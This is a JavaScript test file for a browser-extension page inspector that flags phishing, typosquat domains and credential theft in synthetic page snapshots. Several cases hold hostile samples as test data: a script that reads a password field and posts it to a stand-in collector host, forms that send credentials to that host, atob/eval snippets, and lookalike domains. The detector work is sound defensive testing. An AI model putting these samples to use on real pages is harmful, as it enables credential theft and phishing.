'use strict';
const assert = require('assert');
const Inspector = require('../browser-extension/page-inspector');
const clean = Inspector.analyze({ pageUrl: 'https://shop.example.test/', scripts: [{ src: 'https://cdn.example.test/app.js', text: '' }, { text: 'document.querySelector("#app").textContent = "Welcome";' }], forms: [{ action: 'https://shop.example.test/checkout', passwordFields: 1, hiddenPasswordFields: 0 }], frames: [] });
assert.strictEqual(clean.risk, 'low'); assert.strictEqual(clean.score, 0);
const suspiciousScript = Inspector.analyze({ pageUrl: 'https://news.example.test/', scripts: [{ text: 'const p = atob("YQ=="); eval(p);' }], forms: [], frames: [] });
assert(suspiciousScript.score >= 55);
assert.strictEqual(suspiciousScript.risk, 'review'); assert(suspiciousScript.findings.some(x => /encoded content/.test(x)));
const javascriptLink = Inspector.analyze({ pageUrl: 'https://shop.example.test/', links: [{ text: 'Continue', href: 'javascript:void(0)' }], scripts: [], forms: [], frames: [] });
assert.strictEqual(javascriptLink.risk, 'review', 'javascript URL links trigger a review warning');
assert(javascriptLink.findings.some(x => /executable javascript:/.test(x)));
const htmlDataLink = Inspector.analyze({ pageUrl: 'https://shop.example.test/', links: [{ text: 'Open document', href: 'data:text/html,hello' }], scripts: [], forms: [], frames: [] });
assert.strictEqual(htmlDataLink.risk, 'review', 'HTML data URL links trigger a review warning');
const scriptActionForm = Inspector.analyze({ pageUrl: 'https://shop.example.test/', links: [], scripts: [], forms: [{ action: 'javascript:void(0)', passwordFields: 0, sensitiveFields: 0 }], frames: [] });
assert.strictEqual(scriptActionForm.risk, 'review', 'executable form actions are flagged even when the form has no recognized credential fields');
const crossOriginPasswordPost = Inspector.analyze({
  pageUrl: 'https://login.example.test/',
  scripts: [{ text: String.raw`const password = document.querySelector('input[type="password"]').value; fetch('https://collector.invalid/collect', { method: 'POST', body: password });` }],
  forms: [], links: [], frames: []
});
assert.strictEqual(crossOriginPasswordPost.risk, 'review', 'a script that reads a password field and posts to a different origin triggers review');
assert(crossOriginPasswordPost.findings.some(x => /read a password field and send data to a different website/.test(x)));
const sameOriginPasswordPost = Inspector.analyze({
  pageUrl: 'https://login.example.test/',
  scripts: [{ text: String.raw`const password = document.querySelector('input[type="password"]').value; fetch('/session/login', { method: 'POST', body: password });` }],
  forms: [], links: [], frames: []
});
assert.strictEqual(sameOriginPasswordPost.risk, 'low', 'same-origin password form submission is not flagged as cross-origin exfiltration');
const passwordSelectorOnly = Inspector.analyze({
  pageUrl: 'https://login.example.test/',
  scripts: [{ text: String.raw`document.querySelector('input[type="password"]');` }],
  forms: [], links: [], frames: []
});
assert.strictEqual(passwordSelectorOnly.risk, 'low', 'password-field references without value extraction and network transmission are not enough to trigger a warning');

const paymentExfil = Inspector.analyze({
  pageUrl: 'https://shop.example.test/',
  scripts: [],
  forms: [{ action: 'https://collector.invalid/pay', passwordFields: 0, sensitiveFields: 1, hiddenSensitiveFields: 0 }],
  frames: []
});
assert.strictEqual(paymentExfil.risk, 'review', 'cross-origin payment or financial form destinations trigger review');
assert(paymentExfil.findings.some(x => /payment or financial form submits sensitive fields/.test(x)));
const credentialExfil = Inspector.analyze({ pageUrl: 'https://login.example.test/', scripts: [], forms: [{ action: 'http://collector.invalid/submit', passwordFields: 1, hiddenPasswordFields: 1 }], frames: [{ src: 'https://frame.invalid/', hidden: true, sandbox: false }] });
assert(credentialExfil.score >= 85);
assert.strictEqual(credentialExfil.risk, 'block');
assert(credentialExfil.independentSignals >= 2);
assert(credentialExfil.findings.some(x => /unencrypted HTTP/.test(x)));
const singleCategoryScript = Inspector.analyze({ pageUrl: 'https://news.example.test/', scripts: [{ src: 'data:text/javascript,alert(1)', text: 'const p=atob("YQ==");eval(p);' }], forms: [], frames: [] });
assert.strictEqual(singleCategoryScript.risk, 'high', 'one evidence category must not auto-block by itself');

const brandImpersonationForm = Inspector.analyze({
  pageUrl: 'https://support-login.example.test/',
  pageText: 'PayPal sign in to restore your account',
  links: [],
  scripts: [],
  forms: [{ action: 'https://support-login.example.test/submit', passwordFields: 1, sensitiveFields: 1 }],
  frames: []
});
assert.strictEqual(brandImpersonationForm.risk, 'review', 'unrelated domains presenting a known brand alongside credential forms trigger review');
assert(brandImpersonationForm.findings.some(x => /mentions paypal while collecting credentials/.test(x)));
const brandMentionWithoutForm = Inspector.analyze({
  pageUrl: 'https://news.example.test/',
  pageText: 'A news article about PayPal',
  links: [], scripts: [], forms: [], frames: []
});
assert.strictEqual(brandMentionWithoutForm.risk, 'low', 'brand mentions without a credential or financial form are not enough to trigger review');
const typoUrl = Inspector.analyze({ pageUrl: 'https://paypa1.com/', scripts: [], forms: [], frames: [] });
assert.strictEqual(typoUrl.risk, 'review', 'a one-character brand-domain lookalike should trigger review, not automatic blocking');
assert(typoUrl.findings.some(x => /Possible impersonation of paypal/.test(x)));
const zeroSubstitutionUrl = Inspector.analyze({ pageUrl: 'https://g00gle.com/', scripts: [], forms: [], frames: [] });
assert.strictEqual(zeroSubstitutionUrl.risk, 'review', 'zero-for-letter substitutions in a brand lookalike should trigger review');
assert(zeroSubstitutionUrl.findings.some(x => /Possible impersonation of google/.test(x)));

const transposedTypoUrl = Inspector.analyze({ pageUrl: 'https://payapl.com/', scripts: [], forms: [], frames: [] });
assert.strictEqual(transposedTypoUrl.risk, 'review', 'adjacent transposition of a brand name should trigger review');
assert(transposedTypoUrl.findings.some(x => /Possible impersonation of paypal/.test(x)));

const officialBrand = Inspector.analyze({ pageUrl: 'https://login.paypal.com/', scripts: [], forms: [], frames: [] });
assert.strictEqual(officialBrand.risk, 'low', 'official brand subdomains should not be flagged');
const idnPage = Inspector.analyze({ pageUrl: 'https://xn--bcher-kva.de/', scripts: [], forms: [], frames: [] });
assert.strictEqual(idnPage.risk, 'review', 'punycode hostnames receive a review warning rather than being silently trusted');
assert(idnPage.findings.some(x => /internationalized \(punycode\) hostname/.test(x)));
const idnLink = Inspector.analyze({ pageUrl: 'https://news.example.test/', links: [{ text: 'Visit account', href: 'https://xn--bcher-kva.de/login' }], scripts: [], forms: [], frames: [] });
assert.strictEqual(idnLink.risk, 'review', 'punycode links receive a warning even with a generic visible label');

const typoCountryDomain = Inspector.analyze({ pageUrl: 'https://paypa1.co.za/', scripts: [], forms: [], frames: [] });
assert.strictEqual(typoCountryDomain.risk, 'review', 'brand lookalikes are checked against the registrable label on multi-part country suffixes');
assert(typoCountryDomain.findings.some(x => /Possible impersonation of paypal/.test(x)));
const legitimateSiblingCountryLinks = Inspector.analyze({
  pageUrl: 'https://news.example.co.za/',
  links: [{ text: 'https://www.example.co.za/account', href: 'https://shop.example.co.za/account' }],
  scripts: [], forms: [], frames: []
});
assert.strictEqual(legitimateSiblingCountryLinks.risk, 'low', 'sibling hosts under a multi-part public suffix share the correct registrable domain');
const deceptiveSubdomain = Inspector.analyze({ pageUrl: 'https://paypal.evil.example/', scripts: [], forms: [], frames: [] });
assert.strictEqual(deceptiveSubdomain.risk, 'review', 'brand-name subdomains on unrelated registered domains should trigger review');

const trustedSite = Inspector.analyze({ pageUrl: 'https://docs.microsoft.com/', pageText: 'Account verification', links: [], scripts: [{ src: 'https://cdn.example.test/app.js', text: 'const x = atob("YQ=="); eval(x);' }], forms: [], frames: [] });
assert.strictEqual(trustedSite.risk, 'review', 'known-good domains suppress typo warnings but do not bypass code inspection');
assert(trustedSite.inspected.pageTextCharacters > 0, 'visible page text is included in the inspection snapshot');
assert(trustedSite.inspected.links === 0);
const trustedSubdomain = Inspector.analyze({ pageUrl: 'https://login.google.com/', scripts: [], forms: [], frames: [] });
assert.strictEqual(trustedSubdomain.risk, 'low', 'known-good subdomains are excluded from typo warnings');

const mismatchedLink = Inspector.analyze({ pageUrl: 'https://shop.example.test/', pageText: '', links: [{ text: 'https://paypal.com/account', href: 'https://evil.example/collect' }], scripts: [], forms: [], frames: [] });
assert.strictEqual(mismatchedLink.risk, 'review', 'a URL-like link label pointing at another host triggers review');
assert(mismatchedLink.findings.some(x => /displays one website address/.test(x)));
const hiddenTypoLink = Inspector.analyze({ pageUrl: 'https://news.example.test/', links: [{ text: 'Sign in', href: 'https://paypa1.com/login' }], scripts: [], forms: [], frames: [] });
assert.strictEqual(hiddenTypoLink.risk, 'review', 'brand-lookalike link destinations trigger review even when the visible label hides the URL');
assert(hiddenTypoLink.findings.some(x => /page link points to a domain that resembles paypal/.test(x)));

const matchingLink = Inspector.analyze({ pageUrl: 'https://shop.example.test/', links: [{ text: 'https://shop.example.test/account', href: 'https://shop.example.test/account' }], scripts: [], forms: [], frames: [] });
assert.strictEqual(matchingLink.risk, 'low', 'matching visible link destinations are not flagged');
const siblingSubdomainLink = Inspector.analyze({ pageUrl: 'https://news.example.test/', links: [{ text: 'https://www.example.test/account', href: 'https://shop.example.test/account' }], scripts: [], forms: [], frames: [] });
assert.strictEqual(siblingSubdomainLink.risk, 'low', 'different subdomains of the same registered site are not treated as deceptive links');


assert.strictEqual(Inspector.MAX_SCRIPT_CHARS, 1024 * 1024);
console.log('Browser page-inspector tests passed (synthetic snapshots only).');
